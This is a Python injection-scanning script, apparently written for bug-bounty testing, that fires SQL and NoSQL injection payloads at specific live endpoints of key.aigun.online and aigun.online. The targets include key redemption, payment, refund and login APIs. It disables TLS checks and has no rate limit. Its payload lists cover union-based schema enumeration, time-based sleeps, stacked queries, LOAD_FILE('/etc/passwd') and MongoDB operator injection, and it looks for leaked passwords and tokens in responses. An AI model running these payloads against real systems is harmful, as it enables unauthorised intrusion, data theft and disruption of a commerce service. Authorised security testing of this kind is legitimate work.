#!/usr/bin/env python3
"""
Aigun Injection Probe — Full Aggression
Targets: key.aigun.online + aigun.online
No rate limiting. Full payload depth.
"""

import requests
import json
import time
import sys
import os
import urllib3
import concurrent.futures
from datetime import datetime

urllib3.disable_warnings()

# ── Config ──────────────────────────────────────────────────────────────
RESEARCH_HEADER = "Shadowdown"
THREADS = 10
TIMEOUT = 15
OUTPUT_DIR = os.path.join(os.path.dirname(__file__), "aigun-inject-results")
os.makedirs(OUTPUT_DIR, exist_ok=True)

SESSION = requests.Session()
SESSION.headers.update({
    "X-Intigriti-Research": RESEARCH_HEADER,
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Accept": "application/json, text/html, */*",
    "Content-Type": "application/json",
})
SESSION.verify = False

# ── Targets ─────────────────────────────────────────────────────────────
TARGETS = {
    # key.aigun.online CDK endpoints
    "key_redeem": {
        "url": "https://key.aigun.online/api/redeem",
        "method": "POST",
        "params": ["code"],
        "body_template": {"code": "INJECT"},
    },
    "key_json": {
        "url": "https://key.aigun.online/api/json",
        "method": "POST",
        "params": ["code", "payload"],
        "body_template": {"code": "INJECT", "payload": "INJECT"},
    },
    "key_status": {
        "url": "https://key.aigun.online/api/status",
        "method": "POST",
        "params": ["code"],
        "body_template": {"code": "INJECT"},
    },
    "key_activate": {
        "url": "https://key.aigun.online/api/activate",
        "method": "POST",
        "params": ["code"],
        "body_template": {"code": "INJECT"},
    },
    # aigun.online item/order endpoints
    "item_valuation": {
        "url": "https://aigun.online/user/api/index/valuation",
        "method": "POST",
        "params": ["itemId", "quantity", "sku"],
        "body_template": {"itemId": "INJECT", "quantity": 1},
    },
    "item_stock": {
        "url": "https://aigun.online/user/api/index/stock",
        "method": "POST",
        "params": ["itemId", "quantity"],
        "body_template": {"itemId": "INJECT", "quantity": 1},
    },
    "item_pay": {
        "url": "https://aigun.online/user/api/index/pay",
        "method": "POST",
        "params": ["itemId"],
        "body_template": {"itemId": "INJECT"},
    },
    "item_commodity": {
        "url": "https://aigun.online/user/api/index/commodity",
        "method": "POST",
        "params": ["keywords", "limit", "page", "categoryId"],
        "body_template": {"keywords": "INJECT", "limit": 10, "page": 1},
    },
    "item_query": {
        "url": "https://aigun.online/user/api/index/query",
        "method": "POST",
        "params": ["keywords", "page", "limit", "tradeNo"],
        "body_template": {"keywords": "INJECT", "page": 1, "limit": 10},
    },
    "item_refund": {
        "url": "https://aigun.online/user/api/index/requestRefund",
        "method": "POST",
        "params": ["tradeNo"],
        "body_template": {"tradeNo": "INJECT"},
    },
    "item_trade": {
        "url": "https://aigun.online/user/api/order/trade",
        "method": "POST",
        "params": ["itemId", "pay_id", "card_id", "quantity"],
        "body_template": {"itemId": "5", "pay_id": "INJECT", "quantity": 1},
    },
    "item_card": {
        "url": "https://aigun.online/user/api/index/card",
        "method": "POST",
        "params": ["card_id", "itemId"],
        "body_template": {"card_id": "INJECT", "itemId": "5"},
    },
    "auth_login": {
        "url": "https://aigun.online/user/api/authentication/login",
        "method": "POST",
        "params": ["username", "password", "email"],
        "body_template": {"username": "INJECT", "password": "test123"},
    },
}

# ── SQLi Payloads ───────────────────────────────────────────────────────
SQLI_ERROR = [
    "'",
    "''",
    '"',
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' #",
    "' OR 1=1--",
    "' OR 1=1#",
    '" OR "1"="1',
    '" OR 1=1--',
    "') OR ('1'='1",
    "') OR 1=1--",
    "1' OR '1'='1",
    "admin'--",
    "1; --",
    "1'; --",
    "1)) OR ((1=1",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    "1 OR 1=1",
    "1' OR '1'='1",
    "1' AND '1'='1",
    "1' AND '1'='2",
    "' AND 1=1--",
    "' AND 1=2--",
    "\\",
    "' OR ''='",
    "' OR 'x'='x",
]

SQLI_UNION = [
    # MySQL
    "' UNION SELECT 1--",
    "' UNION SELECT 1,2--",
    "' UNION SELECT 1,2,3--",
    "' UNION SELECT 1,2,3,4--",
    "' UNION SELECT 1,2,3,4,5--",
    "' UNION SELECT 1,2,3,4,5,6--",
    "' UNION SELECT 1,2,3,4,5,6,7--",
    "' UNION SELECT 1,2,3,4,5,6,7,8--",
    "' UNION SELECT 1,2,3,4,5,6,7,8,9--",
    "' UNION SELECT 1,2,3,4,5,6,7,8,9,10--",
    "' UNION ALL SELECT 1,2,3--",
    "' UNION ALL SELECT 1,2,3,4--",
    "' UNION ALL SELECT 1,2,3,4,5--",
    # Version / user extraction
    "' UNION SELECT @@version--",
    "' UNION SELECT @@version,2--",
    "' UNION SELECT @@version,2,3--",
    "' UNION SELECT user(),2--",
    "' UNION SELECT user(),2,3--",
    "' UNION SELECT current_user(),2--",
    "' UNION SELECT current_user(),2,3--",
    "' UNION SELECT database(),2--",
    "' UNION SELECT database(),2,3--",
    "' UNION SELECT schema_name,2,3 FROM information_schema.schemata--",
    "' UNION SELECT table_name,2,3 FROM information_schema.tables WHERE table_schema=database()--",
    "' UNION SELECT column_name,2,3 FROM information_schema.columns WHERE table_schema=database()--",
    "' UNION SELECT GROUP_CONCAT(table_name),2,3 FROM information_schema.tables WHERE table_schema=database()--",
    # PostgreSQL
    "' UNION SELECT version()--",
    "' UNION SELECT version(),2--",
    "' UNION SELECT current_user,2--",
    "' UNION SELECT current_database(),2--",
    "' UNION SELECT table_name,2 FROM information_schema.tables WHERE table_schema='public'--",
    # MSSQL
    "' UNION SELECT @@version--",
    "' UNION SELECT DB_NAME()--",
    "' UNION SELECT SYSTEM_USER--",
    "' UNION SELECT name FROM sysdatabases--",
    "' UNION SELECT name,2 FROM sysobjects WHERE xtype='U'--",
    # SQLite
    "' UNION SELECT sql FROM sqlite_master--",
    "' UNION SELECT sql,2 FROM sqlite_master--",
    "' UNION SELECT name,sql FROM sqlite_master WHERE type='table'--",
]

SQLI_TIME = [
    # MySQL
    "' OR SLEEP(5)--",
    "' AND SLEEP(5)--",
    "1' AND SLEEP(5)--",
    "' OR SLEEP(5)#",
    "'; WAITFOR DELAY '0:0:5'--",
    "1; WAITFOR DELAY '0:0:5'--",
    "' AND BENCHMARK(5000000,SHA1('test'))--",
    # PostgreSQL
    "'; SELECT pg_sleep(5)--",
    "' AND pg_sleep(5)--",
    "' OR pg_sleep(5)--",
    "1; SELECT pg_sleep(5)--",
    # SQLite
    "' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))--",
    # Stacked
    "'; SELECT SLEEP(5);--",
    "'; WAITFOR DELAY '0:0:5';--",
]

SQLI_STACKED = [
    # Schema enum
    "'; SELECT table_name FROM information_schema.tables;--",
    "'; SELECT @@version;--",
    "'; SELECT user();--",
    "'; SELECT current_user();--",
    "'; SELECT database();--",
    # OOB
    "'; SELECT LOAD_FILE('/etc/passwd');--",
    "'; SELECT * FROM information_schema.tables;--",
]

# ── NoSQLi Payloads ─────────────────────────────────────────────────────
NOSQLI_PAYLOADS = [
    # Operator injection (JSON body)
    {"$ne": None},
    {"$ne": ""},
    {"$gt": ""},
    {"$gt": 0},
    {"$gte": ""},
    {"$regex": ".*"},
    {"$regex": "^a"},
    {"$regex": "^.{1,}"},
    {"$exists": True},
    {"$nin": []},
    {"$in": ["admin", "root", "test"]},
    {"$where": "1==1"},
    {"$where": "sleep(5000)"},
    # String payloads
    "true",
    "false",
    "null",
    "undefined",
    "NaN",
    "[]",
    "{}",
    '{"$gt":""}',
    '{"$ne":null}',
    '{"$regex":".*"}',
    "[$ne]=1",
    # Array confusion
    [""],
    ["admin"],
    [None],
    [{"$gt": ""}],
]

# ── Detection Signatures ────────────────────────────────────────────────
SQL_ERROR_SIGS = [
    "sql syntax", "mysql", "mariadb", "postgresql", "sqlite",
    "ora-", "microsoft sql", "mssql", "odbc", "syntax error",
    "unterminated", "unrecognized token", "near \"", "you have an error",
    "warning: mysql", "unclosed quotation", "quoted string not properly",
    "pg_query", "pg_exec", "valid postgresql", "npgsql",
    "sqlstate", "driver", "jdbc", "hibernate",
    "sequelize", "typeorm", "prisma", "knex",
    "table_name", "column_name", "information_schema",
    "stack trace", "traceback", "exception", "error in",
    "internal server error", "500",
    "@@version", "current_user", "database()",
    "group_concat", "union select",
]

NOSQL_ERROR_SIGS = [
    "mongoerror", "mongo", "bson", "objectid",
    "castexception", "cast to objectid", "bsontype",
    "documentnotfound", "e11000", "duplicate key",
    "dynamodb", "condition", "validationexception",
    "cannot apply $", "unknown operator", "$where",
    "aggregation", "pipeline", "mapreduce",
]

INTERESTING_SIGS = [
    "root@", "admin", "localhost", "mysql@",
    "version()", "ubuntu", "debian", "centos",
    "information_schema", "pg_catalog",
    "create table", "insert into",
    "table_schema", "table_catalog",
    "/var/", "/etc/", "/usr/",
    "password", "secret", "token", "api_key",
]

# ── Results tracking ────────────────────────────────────────────────────
results = []

def log_hit(target_name, param, payload, response, elapsed, category):
    """Log an interesting finding."""
    hit = {
        "timestamp": datetime.now().isoformat(),
        "target": target_name,
        "param": param,
        "payload": str(payload)[:500],
        "category": category,
        "status": response.status_code if response else None,
        "elapsed_ms": round(elapsed * 1000),
        "response_len": len(response.text) if response else 0,
        "response_preview": response.text[:2000] if response else "",
        "headers": dict(response.headers) if response else {},
    }
    results.append(hit)
    # Live output
    print(f"\n{'='*70}")
    print(f"[!] HIT — {category}")
    print(f"    Target: {target_name}")
    print(f"    Param:  {param}")
    print(f"    Payload: {str(payload)[:200]}")
    print(f"    Status: {hit['status']}  |  Time: {hit['elapsed_ms']}ms  |  Len: {hit['response_len']}")
    print(f"    Body:   {hit['response_preview'][:500]}")
    print(f"{'='*70}")
    return hit

def check_response(resp, elapsed, baseline_time=None):
    """Check response for injection indicators."""
    if resp is None:
        return []
    
    findings = []
    body = resp.text.lower()
    
    # Check SQL error signatures
    for sig in SQL_ERROR_SIGS:
        if sig in body:
            findings.append(f"SQLI_ERROR_SIG:{sig}")
    
    # Check NoSQL error signatures
    for sig in NOSQL_ERROR_SIGS:
        if sig in body:
            findings.append(f"NOSQLI_ERROR_SIG:{sig}")
    
    # Check interesting data leaks
    for sig in INTERESTING_SIGS:
        if sig in body:
            findings.append(f"DATA_LEAK:{sig}")
    
    # Time-based detection
    if elapsed > 4.5:
        findings.append(f"TIME_BASED:elapsed={round(elapsed,2)}s")
    
    # Status anomalies
    if resp.status_code == 500:
        findings.append("SERVER_ERROR:500")
    if resp.status_code == 200 and "error" in body:
        findings.append("SOFT_ERROR:200_with_error")
    
    # Response size anomaly (vs baseline if available)
    if baseline_time and elapsed > baseline_time * 3:
        findings.append(f"TIMING_ANOMALY:3x_baseline")
    
    return findings

def fire_request(url, method, body, timeout=TIMEOUT):
    """Send request and return (response, elapsed_seconds)."""
    start = time.time()
    try:
        if method == "POST":
            if isinstance(body, dict):
                resp = SESSION.post(url, json=body, timeout=timeout)
            else:
                resp = SESSION.post(url, data=body, timeout=timeout)
        else:
            resp = SESSION.get(url, params=body, timeout=timeout)
        elapsed = time.time() - start
        return resp, elapsed
    except requests.exceptions.Timeout:
        elapsed = time.time() - start
        return None, elapsed
    except Exception as e:
        elapsed = time.time() - start
        print(f"    [ERR] {e}")
        return None, elapsed

def get_baseline(target):
    """Get baseline response for clean input."""
    body = {}
    for k, v in target["body_template"].items():
        if v == "INJECT":
            body[k] = "AAAA1111BBBB2222"  # innocuous
        else:
            body[k] = v
    resp, elapsed = fire_request(target["url"], target["method"], body)
    return resp, elapsed

def inject_param(target_name, target, param, payload):
    """Inject a payload into a specific parameter."""
    body = {}
    for k, v in target["body_template"].items():
        if k == param:
            body[k] = payload
        elif v == "INJECT":
            body[k] = "AAAA1111BBBB2222"
        else:
            body[k] = v
    
    url = target["url"]
    # Handle query string params
    if "?" in url and param in url:
        base = url.split("?")[0]
        url = f"{base}?{param}={payload}" if isinstance(payload, str) else url
    
    resp, elapsed = fire_request(url, target["method"], body)
    return resp, elapsed

# ── Main scan logic ─────────────────────────────────────────────────────
def scan_target_sqli(target_name, target):
    """Run all SQLi payloads against all injectable params of a target."""
    print(f"\n{'#'*70}")
    print(f"# SQLi SCAN: {target_name}")
    print(f"# URL: {target['url']}")
    print(f"# Params: {target['params']}")
    print(f"{'#'*70}")
    
    # Baseline
    baseline_resp, baseline_time = get_baseline(target)
    if baseline_resp:
        print(f"  Baseline: {baseline_resp.status_code} | {round(baseline_time*1000)}ms | {len(baseline_resp.text)} bytes")
    else:
        print(f"  Baseline: FAILED | {round(baseline_time*1000)}ms")
    
    injectable_params = [p for p in target["params"] if p in target["body_template"] and target["body_template"].get(p) == "INJECT"]
    if not injectable_params:
        injectable_params = [target["params"][0]]
    
    all_sqli = SQLI_ERROR + SQLI_UNION + SQLI_TIME + SQLI_STACKED
    
    for param in injectable_params:
        print(f"\n  [>] Injecting param: {param}")
        for i, payload in enumerate(all_sqli):
            resp, elapsed = inject_param(target_name, target, param, payload)
            findings = check_response(resp, elapsed, baseline_time)
            
            if findings:
                for f in findings:
                    log_hit(target_name, param, payload, resp, elapsed, f)
            
            # Progress
            if (i + 1) % 20 == 0:
                print(f"    [{i+1}/{len(all_sqli)}] payloads fired...")
    
    print(f"  [✓] SQLi scan complete for {target_name}")

def scan_target_nosqli(target_name, target):
    """Run NoSQLi payloads against all injectable params."""
    print(f"\n{'#'*70}")
    print(f"# NoSQLi SCAN: {target_name}")
    print(f"{'#'*70}")
    
    baseline_resp, baseline_time = get_baseline(target)
    
    injectable_params = [p for p in target["params"] if p in target["body_template"] and target["body_template"].get(p) == "INJECT"]
    if not injectable_params:
        injectable_params = [target["params"][0]]
    
    for param in injectable_params:
        print(f"\n  [>] NoSQLi on param: {param}")
        for i, payload in enumerate(NOSQLI_PAYLOADS):
            resp, elapsed = inject_param(target_name, target, param, payload)
            findings = check_response(resp, elapsed, baseline_time)
            
            if findings:
                for f in findings:
                    log_hit(target_name, param, payload, resp, elapsed, f)
            
            if (i + 1) % 10 == 0:
                print(f"    [{i+1}/{len(NOSQLI_PAYLOADS)}] payloads fired...")
    
    print(f"  [✓] NoSQLi scan complete for {target_name}")

def scan_target_full(target_name):
    """Full injection scan on a single target."""
    target = TARGETS[target_name]
    scan_target_sqli(target_name, target)
    scan_target_nosqli(target_name, target)

def save_results():
    """Save all results to disk."""
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    
    # Full JSON
    out_json = os.path.join(OUTPUT_DIR, f"inject_results_{ts}.json")
    with open(out_json, "w") as f:
        json.dump(results, f, indent=2, default=str)
    print(f"\n[+] Full results: {out_json}")
    
    # Hits-only summary
    hits = [r for r in results if any(cat.startswith(("SQLI_", "NOSQLI_", "DATA_LEAK", "TIME_BASED")) for cat in [r["category"]])]
    out_hits = os.path.join(OUTPUT_DIR, f"inject_hits_{ts}.json")
    with open(out_hits, "w") as f:
        json.dump(hits, f, indent=2, default=str)
    print(f"[+] Hits only:    {out_hits}")
    
    # Quick summary
    out_summary = os.path.join(OUTPUT_DIR, f"inject_summary_{ts}.txt")
    with open(out_summary, "w") as f:
        f.write(f"Aigun Injection Scan — {ts}\n")
        f.write(f"{'='*60}\n")
        f.write(f"Total probes sent: ~{len(results)} hits logged\n")
        f.write(f"Unique categories: {set(r['category'] for r in results)}\n\n")
        for r in results:
            f.write(f"[{r['category']}] {r['target']}.{r['param']} => {r['status']} {r['elapsed_ms']}ms\n")
            f.write(f"  Payload: {r['payload'][:150]}\n")
            f.write(f"  Preview: {r['response_preview'][:300]}\n\n")
    print(f"[+] Summary:      {out_summary}")

# ── Entry ────────────────────────────────────────────────────────────────
def main():
    print(f"""
╔══════════════════════════════════════════════════════════════╗
║              AIGUN INJECTION PROBE — FULL SEND              ║
║  Targets: key.aigun.online + aigun.online                   ║
║  Header:  X-Intigriti-Research: {RESEARCH_HEADER:<27s}║
║  Threads: {THREADS}  |  Timeout: {TIMEOUT}s  |  No rate limit       ║
╚══════════════════════════════════════════════════════════════╝
    """)
    
    target_order = [
        # CDK endpoints first — highest value
        "key_redeem",
        "key_json", 
        "key_status",
        "key_activate",
        # Item/commerce endpoints
        "item_valuation",
        "item_stock",
        "item_pay",
        "item_commodity",
        "item_query",
        "item_refund",
        "item_trade",
        "item_card",
        # Auth — login injection
        "auth_login",
    ]
    
    mode = sys.argv[1] if len(sys.argv) > 1 else "all"
    
    if mode == "all":
        for name in target_order:
            scan_target_full(name)
    elif mode == "key":
        for name in target_order:
            if name.startswith("key_"):
                scan_target_full(name)
    elif mode == "item":
        for name in target_order:
            if name.startswith("item_"):
                scan_target_full(name)
    elif mode == "auth":
        scan_target_full("auth_login")
    elif mode in TARGETS:
        scan_target_full(mode)
    else:
        print(f"Usage: {sys.argv[0]} [all|key|item|auth|<target_name>]")
        print(f"Available targets: {', '.join(target_order)}")
        sys.exit(1)
    
    save_results()
    
    # Final summary
    print(f"\n{'='*60}")
    print(f"SCAN COMPLETE")
    print(f"Total hits logged: {len(results)}")
    categories = {}
    for r in results:
        cat = r["category"].split(":")[0]
        categories[cat] = categories.get(cat, 0) + 1
    for cat, count in sorted(categories.items(), key=lambda x: -x[1]):
        print(f"  {cat}: {count}")
    print(f"{'='*60}")

if __name__ == "__main__":
    main()
